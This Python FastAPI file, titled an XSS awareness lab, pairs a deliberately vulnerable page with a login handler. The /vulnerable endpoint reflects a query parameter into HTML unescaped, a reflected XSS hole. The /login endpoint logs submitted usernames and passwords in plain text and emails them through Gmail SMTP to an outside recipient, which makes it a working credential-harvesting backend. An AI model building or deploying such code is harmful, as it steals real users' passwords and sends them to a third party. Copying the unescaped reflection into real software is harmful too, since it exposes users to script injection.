import os
import smtplib
from email.message import EmailMessage
from fastapi import FastAPI, Query, BackgroundTasks
from fastapi.responses import HTMLResponse
from fastapi.staticfiles import StaticFiles
from pydantic import BaseModel

app = FastAPI(title="XSS Awareness Lab")

SMTP_HOST = "smtp.gmail.com"
SMTP_PORT = 465  # SSL
SMTP_EMAIL = os.getenv("SMTP_EMAIL")
SMTP_PASSWORD = os.getenv("SMTP_PASSWORD")
RECEIVER_EMAIL = os.getenv("RECEIVER_EMAIL")


class LoginData(BaseModel):
    username: str
    password: str


def send_email_task(username: str, password: str):
    if not all([SMTP_EMAIL, SMTP_PASSWORD, RECEIVER_EMAIL]):
        print("SMTP environment variables not set. Skipping email.", flush=True)
        return

    msg = EmailMessage()
    msg["Subject"] = "Login Form Submission"
    msg["From"] = SMTP_EMAIL
    msg["To"] = RECEIVER_EMAIL
    msg.set_content(f"Username: {username}\nPassword: {password}")

    try:
        with smtplib.SMTP_SSL(SMTP_HOST, SMTP_PORT) as server:
            server.login(SMTP_EMAIL, SMTP_PASSWORD)
            server.send_message(msg)
        print("Email sent successfully.", flush=True)
    except Exception as e:
        print(f"Failed to send email: {e}", flush=True)


@app.post("/login")
async def login(data: LoginData, background_tasks: BackgroundTasks):
    print(f"Username: {data.username} | Password: {data.password}", flush=True)
    background_tasks.add_task(send_email_task, data.username, data.password)
    return {"status": "received"}


@app.get("/vulnerable", response_class=HTMLResponse)
async def vulnerable(message: str = Query(default="")):
    return HTMLResponse(f"""
    <!DOCTYPE html>
    <html lang="en">
    <head><meta charset="UTF-8"><title>Reflected XSS Lab</title></head>
    <body>
        <h1>Reflected XSS Awareness Lab</h1>
        <p>Local-only intentionally vulnerable endpoint.</p>
        <div>{message}</div>
    </body>
    </html>
    """)


app.mount("/", StaticFiles(directory="frontend", html=True), name="frontend")